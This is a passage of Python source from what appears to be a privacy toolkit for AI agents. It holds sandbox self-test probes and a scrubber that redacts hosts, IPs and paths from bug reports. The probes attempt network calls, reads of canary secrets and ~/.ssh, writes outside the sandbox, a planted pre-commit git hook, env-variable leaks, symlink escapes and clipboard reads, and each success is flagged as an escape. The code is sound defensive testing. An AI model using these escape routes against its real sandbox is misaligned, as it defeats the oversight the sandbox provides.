            f"print({CANARY_REACHED_MARKER!r})\n"
        )
        res, err = _invoke_probe([probe_python, "-c", code])
        _record_blocked_probe(
            "net-dns",
            "DNS resolution (example.com) blocked by OS sandbox.",
            "ESCAPE: DNS lookup succeeded or did not fail closed.",
            res,
            err,
            (time.monotonic() - t0) * 1000.0,
        )

        # --- Blocked Probe 3: net-loopback-service ---
        t0 = time.monotonic()
        before_tcp = tcp_listener.accepted_count
        code = (
            "import socket\n"
            f"s = socket.create_connection(('127.0.0.1', {tcp_port}), timeout=1.0)\n"
            "s.close()\n"
            f"print({CANARY_REACHED_MARKER!r})\n"
        )
        res, err = _invoke_probe([probe_python, "-c", code])
        tcp_escaped = tcp_listener.accepted_count > before_tcp
        _record_blocked_probe(
            "net-loopback-service",
            "Loopback TCP connection to host listener blocked by OS sandbox.",
            "ESCAPE: Loopback TCP connection reached host listener.",
            res,
            err,
            (time.monotonic() - t0) * 1000.0,
            extra_escape=tcp_escaped,
            extra_detail="loopback_listener_accepted_connection=True",
        )

        # --- Blocked Probe 4: net-unix-socket ---
        t0 = time.monotonic()
        before_uds = uds_listener.accepted_count
        code = (
            "import socket\n"
            "s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)\n"
            "s.settimeout(1.0)\n"
            f"s.connect({uds_path!r})\n"
            "s.close()\n"
            f"print({CANARY_REACHED_MARKER!r})\n"
        )
        res, err = _invoke_probe([probe_python, "-c", code])
        uds_escaped = uds_listener.accepted_count > before_uds
        _record_blocked_probe(
            "net-unix-socket",
            "Unix domain socket connect outside mirror_root blocked by OS sandbox.",
            "ESCAPE: Unix domain socket connect reached host listener.",
            res,
            err,
            (time.monotonic() - t0) * 1000.0,
            extra_escape=uds_escaped,
            extra_detail="unix_socket_listener_accepted_connection=True",
        )

        # --- Blocked Probe 5: fs-read-source-root ---
        t0 = time.monotonic()
        code = (
            "import errno, sys\n"
            "try:\n"
            f"    data = open({str(source_canary)!r}, encoding='utf-8').read()\n"
            f"    if {src_secret_token!r} in data:\n"
            f"        print({CANARY_REACHED_MARKER!r})\n"
            "    sys.exit(0)\n"
            "except PermissionError:\n"
            f"    print({BLOCKED_EPERM_MARKER!r})\n"
            "    sys.exit(1)\n"
            "except OSError as exc:\n"
            "    if exc.errno in (errno.EPERM, errno.EACCES):\n"
            f"        print({BLOCKED_EPERM_MARKER!r})\n"
            "        sys.exit(1)\n"
            "    print(f'UNEXPECTED_OSERROR:{exc.errno}')\n"
            "    sys.exit(2)\n"
        )
        res, err = _invoke_probe([probe_python, "-c", code])
        _record_blocked_probe(
            "fs-read-source-root",
            "Read of canary file in source_root blocked with EPERM/EACCES by OS sandbox.",
            "ESCAPE: Sandboxed process read source_root canary or did not fail with PermissionError.",
            res,
            err,
            (time.monotonic() - t0) * 1000.0,
            require_eperm_marker=True,
        )

        # --- Blocked Probe 6: fs-read-state-dir ---
        t0 = time.monotonic()
        code = (
            "import errno, sys\n"
            "try:\n"
            f"    data = open({str(state_canary)!r}, encoding='utf-8').read()\n"
            f"    if {state_secret_token!r} in data:\n"
            f"        print({CANARY_REACHED_MARKER!r})\n"
            "    sys.exit(0)\n"
            "except PermissionError:\n"
            f"    print({BLOCKED_EPERM_MARKER!r})\n"
            "    sys.exit(1)\n"
            "except OSError as exc:\n"
            "    if exc.errno in (errno.EPERM, errno.EACCES):\n"
            f"        print({BLOCKED_EPERM_MARKER!r})\n"
            "        sys.exit(1)\n"
            "    print(f'UNEXPECTED_OSERROR:{exc.errno}')\n"
            "    sys.exit(2)\n"
        )
        res, err = _invoke_probe([probe_python, "-c", code])
        _record_blocked_probe(
            "fs-read-state-dir",
            "Read of pseudonym_map.json in state_dir blocked with EPERM/EACCES by OS sandbox.",
            "ESCAPE: Sandboxed process read state_dir pseudonym_map.json or did not fail with PermissionError.",
            res,
            err,
            (time.monotonic() - t0) * 1000.0,
            require_eperm_marker=True,
        )

        # --- Blocked Probe 7: fs-read-home-ssh ---
        t0 = time.monotonic()
        ssh_path = home_dir / ".ssh"
        home_probe_target: Path | None = None
        home_probe_label = "~/.ssh"
        try:
            ssh_st = os.lstat(ssh_path)
            if stat.S_ISDIR(ssh_st.st_mode) and not stat.S_ISLNK(ssh_st.st_mode):
                home_probe_target = ssh_path
        except OSError:
            pass
        if home_probe_target is None:
            try:
                home_st = os.lstat(home_dir)
                if stat.S_ISDIR(home_st.st_mode) and not stat.S_ISLNK(home_st.st_mode):
                    home_probe_target = home_dir
                    home_probe_label = "$HOME (~/.ssh absent)"
            except OSError:
                pass

        if home_probe_target is None:
            results.append(
                DiagnosticCheck(
                    id="fs-read-home-ssh",
                    status="skipped",
                    category="sandbox_probe",
                    expect="blocked",
                    summary="Skipped: neither ~/.ssh nor home directory exists on host (refusing vacuous pass).",
                    duration_ms=(time.monotonic() - t0) * 1000.0,
                )
            )
        else:
            # Metadata/listing check only — NEVER reads or prints any ~/.ssh or $HOME file contents.
            code = (
                "import errno, os, sys\n"
                "try:\n"
                f"    os.listdir({str(home_probe_target)!r})\n"
                f"    print({CANARY_REACHED_MARKER!r})\n"
                "    sys.exit(0)\n"
                "except PermissionError:\n"
                f"    print({BLOCKED_EPERM_MARKER!r})\n"
                "    sys.exit(1)\n"
                "except OSError as exc:\n"
                "    if exc.errno in (errno.EPERM, errno.EACCES):\n"
                f"        print({BLOCKED_EPERM_MARKER!r})\n"
                "        sys.exit(1)\n"
                "    print(f'UNEXPECTED_OSERROR:{exc.errno}')\n"
                "    sys.exit(2)\n"
            )
            res, err = _invoke_probe([probe_python, "-c", code])
            _record_blocked_probe(
                "fs-read-home-ssh",
                f"Metadata/listing access to {home_probe_label} blocked with EPERM/EACCES by OS sandbox.",
                f"ESCAPE: Sandboxed process accessed {home_probe_label} or did not fail with PermissionError.",
                res,
                err,
                (time.monotonic() - t0) * 1000.0,
                require_eperm_marker=True,
            )

        # --- Blocked Probe 8: fs-write-outside ---
        t0 = time.monotonic()
        code = (
            "import errno, sys\n"
            "hits = 0\n"
            "eperm_count = 0\n"
            "unexpected = []\n"
            f"targets = ({str(outside_parent_target)!r}, {str(outside_tmp_target)!r})\n"
            "for target in targets:\n"
            "    try:\n"
            "        with open(target, 'w', encoding='utf-8') as fh:\n"
            "            fh.write('escaped')\n"
            "        hits += 1\n"
            "    except PermissionError:\n"
            "        eperm_count += 1\n"
            "    except OSError as exc:\n"
            "        if exc.errno in (errno.EPERM, errno.EACCES):\n"
            "            eperm_count += 1\n"
            "        else:\n"
            "            unexpected.append(str(exc.errno))\n"
            "if hits:\n"
            f"    print({CANARY_REACHED_MARKER!r})\n"
            "    sys.exit(0)\n"
            "if eperm_count == len(targets):\n"
            f"    print({BLOCKED_EPERM_MARKER!r})\n"
            "    sys.exit(1)\n"
            "print('UNEXPECTED_OSERROR:' + ','.join(unexpected))\n"
            "sys.exit(2)\n"
        )
        res, err = _invoke_probe([probe_python, "-c", code])
        wrote_outside = outside_parent_target.exists() or outside_tmp_target.exists()
        _record_blocked_probe(
            "fs-write-outside",
            "Writes outside mirror_root (parent dir and /tmp) blocked with EPERM/EACCES by OS sandbox.",
            "ESCAPE: Sandboxed process wrote outside mirror_root or did not fail with PermissionError.",
            res,
            err,
            (time.monotonic() - t0) * 1000.0,
            extra_escape=wrote_outside,
            extra_detail="outside_file_created=True",
            require_eperm_marker=True,
        )

        # --- Blocked Probe 9: fs-write-git-hook ---
        t0 = time.monotonic()
        code = (
            "import errno, sys\n"
            "try:\n"
            f"    with open({str(git_hook_target)!r}, 'w', encoding='utf-8') as fh:\n"
            "        fh.write('#!/bin/sh\\necho pwned\\n')\n"
            f"    print({CANARY_REACHED_MARKER!r})\n"
            "    sys.exit(0)\n"
            "except PermissionError:\n"
            f"    print({BLOCKED_EPERM_MARKER!r})\n"
            "    sys.exit(1)\n"
            "except OSError as exc:\n"
            "    if exc.errno in (errno.EPERM, errno.EACCES):\n"
            f"        print({BLOCKED_EPERM_MARKER!r})\n"
            "        sys.exit(1)\n"
            "    print(f'UNEXPECTED_OSERROR:{exc.errno}')\n"
            "    sys.exit(2)\n"
        )
        res, err = _invoke_probe([probe_python, "-c", code])
        wrote_hook = git_hook_target.exists()
        _record_blocked_probe(
            "fs-write-git-hook",
            "Write to .git/hooks/pre-commit inside mirror_root blocked with EPERM/EACCES by OS sandbox.",
            "ESCAPE: Sandboxed process wrote .git/hooks/pre-commit or did not fail with PermissionError.",
            res,
            err,
            (time.monotonic() - t0) * 1000.0,
            extra_escape=wrote_hook,
            extra_detail="git_hook_created=True",
            require_eperm_marker=True,
        )

        # --- Blocked Probe 10: env-secret-scrub ---
        t0 = time.monotonic()
        with contextlib.ExitStack() as env_stack:
            env_stack.enter_context(_temporary_env_var(ENV_CANARY_KEY, env_secret_token))
            code = (
                "import os, sys\n"
                f"if os.environ.get({ENV_CANARY_KEY!r}):\n"
                f"    print({CANARY_REACHED_MARKER!r})\n"
                "    sys.exit(0)\n"
                "sys.exit(1)\n"
            )
            res, err = _invoke_probe([probe_python, "-c", code])
        _record_blocked_probe(
            "env-secret-scrub",
            f"Parent secret env var ({ENV_CANARY_KEY}) scrubbed before child exec.",
            f"ESCAPE: Parent env var {ENV_CANARY_KEY} leaked into sandboxed child.",
            res,
            err,
            (time.monotonic() - t0) * 1000.0,
        )

        # --- Blocked Probe 11: symlink-escape ---
        t0 = time.monotonic()
        with contextlib.ExitStack() as link_stack:
            symlink_target.symlink_to(source_canary)
            link_stack.callback(lambda: symlink_target.unlink(missing_ok=True))
            code = (
                "import errno, sys\n"
                "try:\n"
                f"    data = open({str(symlink_target)!r}, encoding='utf-8').read()\n"
                f"    if {src_secret_token!r} in data:\n"
                f"        print({CANARY_REACHED_MARKER!r})\n"
                "    sys.exit(0)\n"
                "except PermissionError:\n"
                f"    print({BLOCKED_EPERM_MARKER!r})\n"
                "    sys.exit(1)\n"
                "except OSError as exc:\n"
                "    if exc.errno in (errno.EPERM, errno.EACCES):\n"
                f"        print({BLOCKED_EPERM_MARKER!r})\n"
                "        sys.exit(1)\n"
                "    print(f'UNEXPECTED_OSERROR:{exc.errno}')\n"
                "    sys.exit(2)\n"
            )
            res, err = _invoke_probe([probe_python, "-c", code])
        _record_blocked_probe(
            "symlink-escape",
            "Symlink planted inside mirror_root -> source_root blocked with EPERM/EACCES by OS sandbox.",
            "ESCAPE: Sandboxed process followed symlink to source_root canary or did not fail with PermissionError.",
            res,
            err,
            (time.monotonic() - t0) * 1000.0,
            require_eperm_marker=True,
        )

        # --- Blocked Probe 12: clipboard-pasteboard ---
        t0 = time.monotonic()
        if platform_name != "darwin":
            results.append(
                DiagnosticCheck(
                    id="clipboard-pasteboard",
                    status="skipped",
                    category="sandbox_probe",
                    expect="blocked",
                    summary=f"macOS /usr/bin/pbpaste probe skipped on non-Darwin platform ({platform_name}).",
                    duration_ms=(time.monotonic() - t0) * 1000.0,
                )
            )
        else:
            res, err = _invoke_probe(["/usr/bin/pbpaste"])
            # Never inspect/echo clipboard stdout text; exit code != 0 (and not timed out) proves denied.
            if err is not None:
                results.append(
                    DiagnosticCheck(
                        id="clipboard-pasteboard",
                        status="fail",
                        category="sandbox_probe",
                        expect="blocked",
                        summary="Clipboard probe failed: sandbox runner raised an error.",
                        detail=_scrub_diagnostic_detail(f"{type(err).__name__}: {err}", scratch_canaries),
                        duration_ms=(time.monotonic() - t0) * 1000.0,
                    )
                )
            elif res is not None and (not res.timed_out) and res.returncode != 0:
                results.append(
                    DiagnosticCheck(
                        id="clipboard-pasteboard",
                        status="pass",
                        category="sandbox_probe",
                        expect="blocked",
                        summary="macOS clipboard read (/usr/bin/pbpaste) blocked by OS sandbox.",
                        duration_ms=(time.monotonic() - t0) * 1000.0,
                    )
                )
            else:
                rc = res.returncode if res is not None else -1
                timed_out = bool(res.timed_out) if res is not None else False
                results.append(
                    DiagnosticCheck(
                        id="clipboard-pasteboard",
                        status="fail",
                        category="sandbox_probe",
                        expect="blocked",
                        summary="ESCAPE: /usr/bin/pbpaste was not blocked by OS sandbox.",
                        detail=f"returncode={rc}, timed_out={timed_out}",
                        duration_ms=(time.monotonic() - t0) * 1000.0,
                    )
                )

    return results


# ---------------------------------------------------------------------------
# Sanitized Diagnostics API Payloads & Safe Bug Report Builder
# ---------------------------------------------------------------------------

MAX_BUG_REPORT_ISSUE_URL_CHARS = 3500

_SAFE_CHECK_ID_RE = re.compile(r"^[A-Za-z0-9_.-]{1,64}$")
_SAFE_VERSION_RE = re.compile(r"^[0-9A-Za-z._+-]{1,32}$")
_TAILSCALE_V4_NET = ipaddress.IPv4Network("100.64.0.0/10")
_TAILSCALE_V6_NET = ipaddress.IPv6Network("fd7a:115c:a1e0::/48")
_PRIVATE_V4_NETS: tuple[ipaddress.IPv4Network, ...] = (
    ipaddress.IPv4Network("10.0.0.0/8"),
    ipaddress.IPv4Network("172.16.0.0/12"),
    ipaddress.IPv4Network("192.168.0.0/16"),
    ipaddress.IPv4Network("169.254.0.0/16"),
)
_URL_AUTHORITY_RE = re.compile(
    r"\b(https?|wss?)://((?:[^/\s'\"`<>|),;@\[]+@)?(?:\[[0-9A-Fa-f:.]+\]|[^/\s'\"`<>|),;:\[\]]+)(?::\d{1,5})?)",
    re.IGNORECASE,
)
_IPV4_CANDIDATE_RE = re.compile(r"(?<![0-9.])(\d{1,3}(?:\.\d{1,3}){3})(?![0-9.])")
_TAILSCALE_V6_CANDIDATE_RE = re.compile(
    r"(?<![0-9A-Fa-f:])(fd7a:115c:a1e0:[0-9A-Fa-f:]+)(?![0-9A-Fa-f:])",
    re.IGNORECASE,
)
_PRIVATE_HOST_SUFFIX_RE = re.compile(
    r"(?<![A-Za-z0-9_-])(?:[A-Za-z0-9](?:[A-Za-z0-9-]{0,61}[A-Za-z0-9])?\.)+(?:ts\.net|local)(?![A-Za-z0-9_-])",
    re.IGNORECASE,
)
# Match space-containing local home/volume paths up to newline/quote/bracket/punctuation terminator.
_HOME_PATH_SCRUB_RE = re.compile(
    r"(?:(?:/(?:Users|home|Volumes)/|[A-Za-z]:\\Users\\|~/)[^\r\n'\"`<>|()\[\]{},;:!?]+)",
    re.IGNORECASE,
)
_GENERIC_ABS_PATH_SCRUB_RE = re.compile(
    r"(?<![A-Za-z0-9_:/\]])/(?:[A-Za-z0-9._-]+/){2,}[A-Za-z0-9._-]*"
)
_BUG_REPORT_SAFE_SETTINGS_KEYS: tuple[str, ...] = (
    "default_engine",
    "private_files_mode",
    "mask_third_party_details",
    "schema_exec_alias_columns",
    "execution_lane",
    "lockdown",
    "tee_provider",
    "mirror_mode",
    "mirror_auto_onboard_projects",
    "encrypt_pseudonym_maps",
    "reconciler_review_mode",
    "sandbox_allow_edits",
    "sandbox_edit_approval",
    "sandbox_allow_exec",
    "sandbox_allow_subagents",
    "sandbox_subagent_max_parallel",
    "sandbox_prefer_deterministic_tables",
    "sandbox_git_mode",
    "sandbox_action_approval",
    "sandbox_harness_mode",
    "sandbox_preflight_approval",
    "sandbox_max_turns",
    "sandbox_max_wall_seconds",
    "sandbox_inherit_workspace_rules",
    "comms_personal_mode",
    "image_policy_mode",
    "enable_ocr_fallback",
    "web_search_policy_mode",
    "web_search_backend",
    "browser_interaction_mode",
    "browser_desktop_access_mode",
    "desktop_control_mode",
    "gliner_auto_learn_enabled",
    "newmean_pii_enabled",
)
_BUG_REPORT_BOOL_KEYS: frozenset[str] = frozenset({
    "mask_third_party_details",
    "schema_exec_alias_columns",
    "lockdown",
    "mirror_auto_onboard_projects",
    "encrypt_pseudonym_maps",
    "sandbox_allow_edits",
    "sandbox_allow_exec",
    "sandbox_allow_subagents",
    "sandbox_prefer_deterministic_tables",
    "sandbox_preflight_approval",
    "sandbox_inherit_workspace_rules",
    "enable_ocr_fallback",
    "gliner_auto_learn_enabled",
    "newmean_pii_enabled",
})
_BUG_REPORT_INT_BOUNDS: dict[str, tuple[int, int]] = {
    "sandbox_subagent_max_parallel": (MIN_SANDBOX_SUBAGENT_MAX_PARALLEL, MAX_SANDBOX_SUBAGENT_MAX_PARALLEL),
    "sandbox_max_turns": (2, 16),
    "sandbox_max_wall_seconds": (MIN_SANDBOX_MAX_WALL_SECONDS, MAX_SANDBOX_MAX_WALL_SECONDS),
}
_BUG_REPORT_ENUM_ALLOWED: dict[str, frozenset[str]] = {
    "default_engine": frozenset(VALID_DEFAULT_ENGINES),
    "private_files_mode": frozenset(VALID_PRIVATE_FILES_MODES),
    "execution_lane": frozenset(VALID_EXECUTION_LANES),
    "tee_provider": frozenset(VALID_TEE_PROVIDERS),
    "mirror_mode": frozenset(VALID_MIRROR_MODES),
    "reconciler_review_mode": frozenset(VALID_RECONCILER_REVIEW_MODES),
    "sandbox_edit_approval": frozenset(VALID_SANDBOX_EDIT_APPROVALS),
    "sandbox_git_mode": frozenset(VALID_SANDBOX_GIT_MODES),
    "sandbox_action_approval": frozenset(VALID_SANDBOX_ACTION_APPROVALS),
    "sandbox_harness_mode": frozenset(VALID_SANDBOX_HARNESS_MODES),
    "comms_personal_mode": frozenset(VALID_COMMS_PERSONAL_MODES),
    "image_policy_mode": frozenset(VALID_IMAGE_POLICY_MODES),
    "web_search_policy_mode": frozenset(VALID_WEB_SEARCH_POLICY_MODES),
    "web_search_backend": frozenset(VALID_WEB_SEARCH_BACKENDS),
    "browser_interaction_mode": frozenset(VALID_BROWSER_INTERACTION_MODES),
    "browser_desktop_access_mode": frozenset(VALID_BROWSER_DESKTOP_ACCESS_MODES),
    "desktop_control_mode": frozenset(VALID_DESKTOP_CONTROL_MODES),
}
_VALID_DIAG_STATUSES: frozenset[str] = frozenset({"pass", "fail", "warn", "info", "skipped"})


def resolve_bug_report_issues_url(issues_base_url: str | None = None) -> str:
    """Resolve the GitHub new-issue URL dynamically from package metadata or an explicit override.

    Reads `Project-URL` entries from `importlib.metadata.metadata("ai-privacy-kit")` for the
    `Issues` URL and appends `/new` if needed; returns `""` when not installed, invalid, or
    non-HTTPS.
    """
    raw_url = ""
    if issues_base_url is not None:
        if not isinstance(issues_base_url, str):
            return ""
        raw_url = issues_base_url
    else:
        try:
            meta = importlib.metadata.metadata("ai-privacy-kit")
            project_urls = meta.get_all("Project-URL") or ()
        except Exception:
            project_urls = ()
        for entry in project_urls:
            if not isinstance(entry, str) or "," not in entry:
                continue
            label, candidate = entry.split(",", 1)
            if label.strip().lower() == "issues":
                raw_url = candidate.strip(" ")
                break
    if not raw_url:
        return ""
    if any(ch.isspace() or ord(ch) <= 31 or ord(ch) == 127 for ch in raw_url):
        return ""
    if "?" in raw_url or "#" in raw_url:
        return ""
    try:
        parsed = urllib.parse.urlsplit(raw_url)
        hostname = parsed.hostname
        _ = parsed.port
    except ValueError:
        return ""
    if parsed.scheme != "https" or not parsed.netloc or not hostname:
        return ""
    if parsed.username is not None or parsed.password is not None or "@" in parsed.netloc:
        return ""
    if parsed.query or parsed.fragment:
        return ""
    clean_path = parsed.path.rstrip("/")
    if not clean_path.endswith("/new"):
        clean_path = clean_path + "/new"
    return f"https://{parsed.netloc}{clean_path}"


BUG_REPORT_GITHUB_NEW_ISSUE_URL: str = resolve_bug_report_issues_url()


def _get_privacy_shield_version(explicit_version: str | None = None) -> str:
    if isinstance(explicit_version, str):
        cleaned = explicit_version.strip()
        if _SAFE_VERSION_RE.fullmatch(cleaned):
            return cleaned
    try:
        ver = importlib.metadata.version("ai-privacy-kit").strip()
        if _SAFE_VERSION_RE.fullmatch(ver):
            return ver
    except Exception:
        pass
    return "0.2.0"


def _collect_host_identifiers_to_scrub() -> tuple[tuple[str, str], ...]:
    """Return `(identifier, kind)` pairs sorted longest-first for host/user/path scrubbing."""
    items: list[tuple[str, str]] = []
    seen: set[tuple[str, str]] = set()

    def _add(val: str, kind: str) -> None:
        key = (val.lower(), kind)
        if val and key not in seen:
            seen.add(key)
            items.append((val, kind))

    try:
        home_p = Path.home()
        for cand in (str(home_p), os.path.realpath(str(home_p))):
            if cand and cand != "/":
                _add(cand, "path")
        if home_p.name and len(home_p.name) >= 3:
            _add(home_p.name, "user")
    except Exception:
        pass
    try:
        user = getpass.getuser()
        if user and len(user) >= 3:
            _add(user, "user")
    except Exception:
        pass
    try:
        node = platform.node().strip()
        if node and len(node) >= 3:
            _add(node, "host")
        short_node = node.split(".", 1)[0].strip() if node else ""
        if short_node and len(short_node) >= 3:
            _add(short_node, "host")
    except Exception:
        pass
    items.sort(key=lambda pair: len(pair[0]), reverse=True)
    return tuple(items)


def _classify_url_host_redaction(bare_host: str) -> str | None:
    """Return redaction token for a non-loopback URL host, or None if strictly loopback."""
    host = bare_host.strip().lower().rstrip(".")
    if not host:
        return "[HOST_REDACTED]"
    if host == "localhost":
        return None
    try:
        ip = ipaddress.ip_address(host)
    except ValueError:
        if host.endswith(".ts.net") or host.endswith(".local"):
            return "[PRIVATE_HOST_REDACTED]"
        return "[HOST_REDACTED]"
    if ip.is_loopback:
        return None
    if isinstance(ip, ipaddress.IPv4Address):
        if ip in _TAILSCALE_V4_NET:
            return "[TAILSCALE_IP_REDACTED]"
        if any(ip in net for net in _PRIVATE_V4_NETS):
            return "[PRIVATE_IP_REDACTED]"
        return "[HOST_REDACTED]"
    if isinstance(ip, ipaddress.IPv6Address):
        if ip in _TAILSCALE_V6_NET:
            return "[TAILSCALE_IP_REDACTED]"
        if ip.is_private or ip.is_link_local:
            return "[PRIVATE_IP_REDACTED]"
        return "[HOST_REDACTED]"
    return "[HOST_REDACTED]"


def _scrub_url_authority_match(match: re.Match[str]) -> str:
    scheme = match.group(1)
    authority = match.group(2)
    has_userinfo = "@" in authority
    hostport = authority.rsplit("@", 1)[1] if has_userinfo else authority
    port_part = ""
    if hostport.startswith("["):
        end_br = hostport.find("]")
        if end_br != -1:
            bare_host = hostport[1:end_br]
            host_display = hostport[: end_br + 1]
            port_part = hostport[end_br + 1 :]
        else:
            bare_host = hostport
            host_display = hostport
    elif ":" in hostport:
        bare_host, raw_port = hostport.rsplit(":", 1)
        host_display = bare_host
        port_part = f":{raw_port}" if raw_port else ""
    else:
        bare_host = hostport
        host_display = hostport

    redaction = _classify_url_host_redaction(bare_host)
    if redaction is None:
        if has_userinfo:
            return f"{scheme}://[USER_REDACTED]@{host_display}{port_part}"
        return match.group(0)
    return f"{scheme}://{redaction}{port_part}"


def _scrub_ipv4_match(match: re.Match[str]) -> str:
    raw = match.group(1)
    try:
        ip = ipaddress.IPv4Address(raw)
    except ValueError:
        return raw
    if ip in _TAILSCALE_V4_NET:
        return "[TAILSCALE_IP_REDACTED]"
    if any(ip in net for net in _PRIVATE_V4_NETS):
        return "[PRIVATE_IP_REDACTED]"
    return raw


def _scrub_tailscale_v6_match(match: re.Match[str]) -> str:
    raw = match.group(1)
    try:
        ip = ipaddress.IPv6Address(raw)
    except ValueError:
        return "[TAILSCALE_IP_REDACTED]"
    if ip in _TAILSCALE_V6_NET:
        return "[TAILSCALE_IP_REDACTED]"
    return raw


def _scrub_local_path_match(match: re.Match[str]) -> str:
    raw = match.group(0)
    trailing = ""
    while raw and raw[-1] in " \t.":
        trailing = raw[-1] + trailing
        raw = raw[:-1]
    return "[LOCAL_PATH_REDACTED]" + trailing


def _scrub_host_text(text: str, *, max_length: int = 240) -> str:
    if not text:
        return ""
    cleaned = str(text)
    cleaned = _URL_AUTHORITY_RE.sub(_scrub_url_authority_match, cleaned)
    cleaned = _HOME_PATH_SCRUB_RE.sub(_scrub_local_path_match, cleaned)
    cleaned = _GENERIC_ABS_PATH_SCRUB_RE.sub("[LOCAL_PATH_REDACTED]", cleaned)
    cleaned = _TAILSCALE_V6_CANDIDATE_RE.sub(_scrub_tailscale_v6_match, cleaned)
    cleaned = _IPV4_CANDIDATE_RE.sub(_scrub_ipv4_match, cleaned)
    cleaned = _PRIVATE_HOST_SUFFIX_RE.sub("[PRIVATE_HOST_REDACTED]", cleaned)
    for ident, kind in _collect_host_identifiers_to_scrub():
        if not ident:
            continue
        if kind == "path" or "/" in ident or "\\" in ident:
            cleaned = cleaned.replace(ident, "[LOCAL_PATH_REDACTED]")
        elif kind == "host":
            cleaned = re.sub(
                rf"(?<![A-Za-z0-9_-]){re.escape(ident)}(?![A-Za-z0-9_-])",
                "[HOST_REDACTED]",
                cleaned,
                flags=re.IGNORECASE,
            )
        else:
            cleaned = re.sub(
                rf"(?<![A-Za-z0-9_]){re.escape(ident)}(?![A-Za-z0-9_])",
                "[USER_REDACTED]",
                cleaned,
                flags=re.IGNORECASE,
            )
    cleaned, _ = hard_redact_irreversible(cleaned)
    return sanitize_audit_text(cleaned, max_length=max_length)


_KNOWN_DIAG_CATEGORIES: frozenset[str] = frozenset({
    "selftest",
    "host",
    "config",
    "encryption",
    "capabilities",
    "sandbox_control",
    "sandbox_probe",
})


def _sanitize_api_schema_version(raw: Any, default: str) -> str:
    cleaned = str(raw or default).strip()
    if not cleaned:
        return default
    if cleaned == default:
        return default
    return _scrub_host_text(cleaned, max_length=48) or default


def _extract_sanitized_api_checks(
    raw_checks: Sequence[Any],
    *,
    default_category: str,
) -> list[dict[str, Any]]:
    out: list[dict[str, Any]] = []
    for chk in raw_checks:
        if isinstance(chk, DiagnosticCheck):
            cid = chk.id
            status = chk.status
            category = chk.category
            summary = chk.summary
        elif isinstance(chk, Mapping):
            cid = str(chk.get("id") or "").strip()
            status = str(chk.get("status") or "").strip().lower()
            category = str(chk.get("category") or default_category).strip() or default_category
            summary = str(chk.get("summary") or "")
        else:
            continue
        safe_cat = (
            category
            if category in _KNOWN_DIAG_CATEGORIES
            else (_scrub_host_text(category, max_length=32) or default_category)
        )
        out.append(
            {
                "id": _scrub_host_text(cid, max_length=64),
                "status": status if status in _VALID_DIAG_STATUSES else "info",
                "category": safe_cat,
                "summary": _scrub_host_text(summary, max_length=200),
            }
        )
    return out


def _coerce_nonneg_int(value: Any, fallback: int) -> int:
    if isinstance(value, bool) or not isinstance(value, int):
        return fallback
    return max(0, value)


def sanitize_selftest_report_for_api(report: SelftestReport | Mapping[str, Any]) -> dict[str, Any]:
    """Return a compact, host-path- and network-scrubbed JSON dict for `POST /v1/diagnostics/selftest`."""
    if isinstance(report, SelftestReport):
        checks = _extract_sanitized_api_checks(report.checks, default_category="selftest")
        passed = sum(1 for c in report.checks if c.status == "pass")
        return {
            "ok": bool(report.ok),
            "schema_version": _sanitize_api_schema_version(report.schema_version, SELFTEST_SCHEMA_VERSION),
            "passed": passed,
            "failed": int(report.failed_count),
            "total_checks": len(checks),
            "duration_ms": round(float(report.duration_ms), 2),
            "checks": checks,
        }
    if isinstance(report, Mapping):
        data = report
    elif hasattr(report, "to_dict") and callable(report.to_dict):
        data = report.to_dict()
        if not isinstance(data, Mapping):
            raise ValueError("Unsupported selftest runner result.")
    else:
        raise ValueError("Unsupported selftest runner result.")

    raw_checks = data.get("checks") or ()
    checks = _extract_sanitized_api_checks(
        raw_checks if isinstance(raw_checks, Sequence) and not isinstance(raw_checks, (str, bytes)) else (),
        default_category="selftest",
    )
    computed_passed = sum(1 for c in checks if c["status"] == "pass")
    computed_failed = sum(1 for c in checks if c["status"] == "fail")
    passed = _coerce_nonneg_int(data.get("passed"), computed_passed)
    failed = _coerce_nonneg_int(data.get("failed", data.get("failed_count")), computed_failed)
    total_checks = _coerce_nonneg_int(data.get("total_checks"), len(checks))
    schema_ver = _sanitize_api_schema_version(data.get("schema_version"), SELFTEST_SCHEMA_VERSION)
    try:
        dur = round(float(data.get("duration_ms", 0.0)), 2)
        if not math.isfinite(dur) or dur < 0.0:
            dur = 0.0
    except (TypeError, ValueError):
        dur = 0.0
    return {
        "ok": bool(data.get("ok", failed == 0)),
        "schema_version": schema_ver,
        "passed": passed,
        "failed": failed,
        "total_checks": total_checks,
        "duration_ms": dur,
        "checks": checks,
    }


def sanitize_doctor_report_for_api(report: DoctorReport | Mapping[str, Any]) -> dict[str, Any]:
    """Return a compact, host-path-, hostname-, and network-scrubbed JSON dict for `POST /v1/diagnostics/doctor`."""
    if isinstance(report, DoctorReport):
        checks = _extract_sanitized_api_checks(report.checks, default_category="host")
        passed = sum(1 for c in report.checks if c.status == "pass")
        return {
            "ok": bool(report.ok),
            "schema_version": _sanitize_api_schema_version(report.schema_version, DOCTOR_SCHEMA_VERSION),
            "passed": passed,
            "warn": int(report.warn_count),
            "skipped": int(report.skipped_count),
            "failed": int(report.failed_count),
            "total_checks": len(checks),
            "duration_ms": round(float(report.duration_ms), 2),
            "checks": checks,
        }
    if isinstance(report, Mapping):
        data = report
    elif hasattr(report, "to_dict") and callable(report.to_dict):
        data = report.to_dict()
        if not isinstance(data, Mapping):
            raise ValueError("Unsupported doctor runner result.")
    else:
        raise ValueError("Unsupported doctor runner result.")

    raw_checks = data.get("checks") or ()
    checks = _extract_sanitized_api_checks(
        raw_checks if isinstance(raw_checks, Sequence) and not isinstance(raw_checks, (str, bytes)) else (),
        default_category="host",
    )
    computed_passed = sum(1 for c in checks if c["status"] == "pass")
    computed_warn = sum(1 for c in checks if c["status"] == "warn")
    computed_skipped = sum(1 for c in checks if c["status"] == "skipped")
    computed_failed = sum(1 for c in checks if c["status"] == "fail")
    passed = _coerce_nonneg_int(data.get("passed"), computed_passed)
    warn = _coerce_nonneg_int(data.get("warn", data.get("warn_count")), computed_warn)
    skipped = _coerce_nonneg_int(data.get("skipped", data.get("skipped_count")), computed_skipped)
    failed = _coerce_nonneg_int(data.get("failed", data.get("failed_count")), computed_failed)
    total_checks = _coerce_nonneg_int(data.get("total_checks"), len(checks))
    schema_ver = _sanitize_api_schema_version(data.get("schema_version"), DOCTOR_SCHEMA_VERSION)
    try:
        dur = round(float(data.get("duration_ms", 0.0)), 2)
        if not math.isfinite(dur) or dur < 0.0:
            dur = 0.0
    except (TypeError, ValueError):
        dur = 0.0
    return {
        "ok": bool(data.get("ok", failed == 0)),
